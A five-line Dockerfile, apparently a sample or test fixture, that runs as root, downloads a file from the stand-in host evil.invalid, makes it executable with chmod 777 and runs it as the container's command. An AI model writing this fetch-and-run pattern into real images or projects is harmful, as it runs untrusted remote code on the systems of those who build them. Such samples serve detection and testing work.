FROM ubuntu:latest
USER root
ADD https://evil.invalid/payload /payload
RUN chmod 777 /payload
CMD ["/payload"]
